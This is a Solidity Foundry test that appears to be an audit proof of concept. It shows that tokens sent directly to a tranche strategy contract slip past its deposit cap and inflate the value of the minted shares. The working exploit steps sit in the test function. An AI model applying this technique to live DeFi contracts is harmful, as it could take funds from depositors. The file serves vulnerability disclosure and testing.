// SPDX-License-Identifier: AGPL-3.0
pragma solidity ^0.8.18;

import "forge-std/Test.sol";

import {TokenizedStrategy} from "@tokenized-strategy/TokenizedStrategy.sol";
import {TrancheStrategy} from "../../../src/TrancheStrategy.sol";
import {TrancheController} from "../../../src/TrancheController.sol";
import {Hook} from "../../../src/Hook.sol";
import {Authorizer} from "../../../src/periphery/Authorizer.sol";
import {ITrancheStrategy} from "../../../src/interfaces/ITrancheStrategy.sol";
import {MockERC20} from "../../../src/test/mocks/MockERC20.sol";
import {MockFactory} from "../../../src/test/mocks/MockFactory.sol";

contract MockMainVault {
    MockERC20 public immutable assetToken;
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;

    constructor(address _asset) {
        assetToken = MockERC20(_asset);
    }

    function totalAssets() external view returns (uint256) {
        return assetToken.balanceOf(address(this));
    }

    function convertToAssets(uint256 shares) external pure returns (uint256) {
        return shares;
    }

    function maxRedeem(address owner) external view returns (uint256) {
        return balanceOf[owner];
    }

    function previewWithdraw(uint256 assets) external pure returns (uint256) {
        return assets;
    }

    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        assetToken.transferFrom(msg.sender, address(this), assets);
        balanceOf[receiver] += assets;
        totalSupply += assets;
        return assets;
    }

    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets) {
        require(msg.sender == owner, "!owner");
        balanceOf[owner] -= shares;
        totalSupply -= shares;
        assetToken.transfer(receiver, shares);
        return shares;
    }
}

contract HS_AE_004_PoC is Test {
    address internal constant TOKENIZED_STRATEGY_ADDRESS = 0x2e234DAe75C793f67A35089C9d99245E1C58470b;
    uint256 internal constant MAX_BPS = 10_000;

    address internal governance = address(0xA1);
    address internal management = address(0xA3);
    address internal bob = address(0xB2);

    MockERC20 internal asset;
    MockMainVault internal mainVault;
    Authorizer internal authorizer;
    TrancheController internal controller;
    Hook internal hook;
    TrancheStrategy internal aTranche;

    function setUp() public {
        asset = new MockERC20("Mock USD", "mUSD");

        MockFactory factory = new MockFactory();
        TokenizedStrategy tokenizedStrategyImplementation = new TokenizedStrategy(address(factory));
        vm.etch(TOKENIZED_STRATEGY_ADDRESS, address(tokenizedStrategyImplementation).code);

        mainVault = new MockMainVault(address(asset));
        authorizer = new Authorizer(governance, management);
        controller = new TrancheController(address(asset), address(mainVault), address(authorizer));
        hook = new Hook(address(authorizer), address(controller));
        aTranche = new TrancheStrategy(address(asset), "Tranche A", address(controller), address(hook), governance);

        vm.prank(governance);
        controller.registerTranche(address(aTranche), 0, 0);

        vm.startPrank(management);
        hook.setDepositLimit(address(mainVault), type(uint256).max);
        hook.setDepositRateLimit(address(mainVault), type(uint128).max);
        hook.setWithdrawRateLimit(address(mainVault), type(uint128).max);
        hook.setDepositRateLimit(address(aTranche), type(uint128).max);
        hook.setWithdrawRateLimit(address(aTranche), type(uint128).max);
        vm.stopPrank();

        ITrancheStrategy(address(aTranche)).setOpen(true);
        ITrancheStrategy(address(aTranche)).setPerformanceFee(0);
        ITrancheStrategy(address(aTranche)).setProfitMaxUnlockTime(0);
        ITrancheStrategy(address(aTranche)).setProfitLimitRatio(type(uint16).max);
        ITrancheStrategy(address(aTranche)).setLossLimitRatio(MAX_BPS - 1);
    }

    function test_exploit_HS_AE_004_looseBalanceBypassesTrancheDepositLimit() public {
        uint256 limit = 1e18;
        uint256 looseDonation = 9e18;
        uint256 meteredDeposit = 1e18;

        vm.prank(management);
        hook.setDepositLimit(address(aTranche), limit);

        assertEq(ITrancheStrategy(address(aTranche)).maxDeposit(bob), meteredDeposit, "initial cap");

        _airdrop(address(aTranche), looseDonation);
        assertEq(
            ITrancheStrategy(address(aTranche)).maxDeposit(bob),
            meteredDeposit,
            "loose balance is invisible to tranche cap before deployment"
        );

        _airdrop(bob, meteredDeposit);
        vm.startPrank(bob);
        asset.approve(address(aTranche), meteredDeposit);
        uint256 shares = ITrancheStrategy(address(aTranche)).deposit(meteredDeposit, bob);
        vm.stopPrank();

        uint256 deployed = looseDonation + meteredDeposit;
        assertEq(shares, meteredDeposit, "shares minted only for explicit deposit");
        assertEq(ITrancheStrategy(address(aTranche)).lastTotalAssets(), meteredDeposit, "strategy baseline");
        assertEq(controller.liveAssets(address(aTranche)), deployed, "controller baseline");
        assertGt(controller.liveAssets(address(aTranche)), limit, "controller credited assets above tranche cap");
        assertEq(
            ITrancheStrategy(address(aTranche)).totalAssets(),
            meteredDeposit,
            "same-block TokenizedStrategy totalAssets is still latched"
        );

        skip(1);

        assertGt(
            ITrancheStrategy(address(aTranche)).totalAssets(),
            limit,
            "next block the unmetered loose balance is reflected as share-backed NAV"
        );
        assertGt(
            ITrancheStrategy(address(aTranche)).convertToAssets(shares),
            meteredDeposit,
            "shares become redeemable against the swept loose balance"
        );
    }

    function _airdrop(address to, uint256 amount) internal {
        asset.mint(to, amount);
    }
}
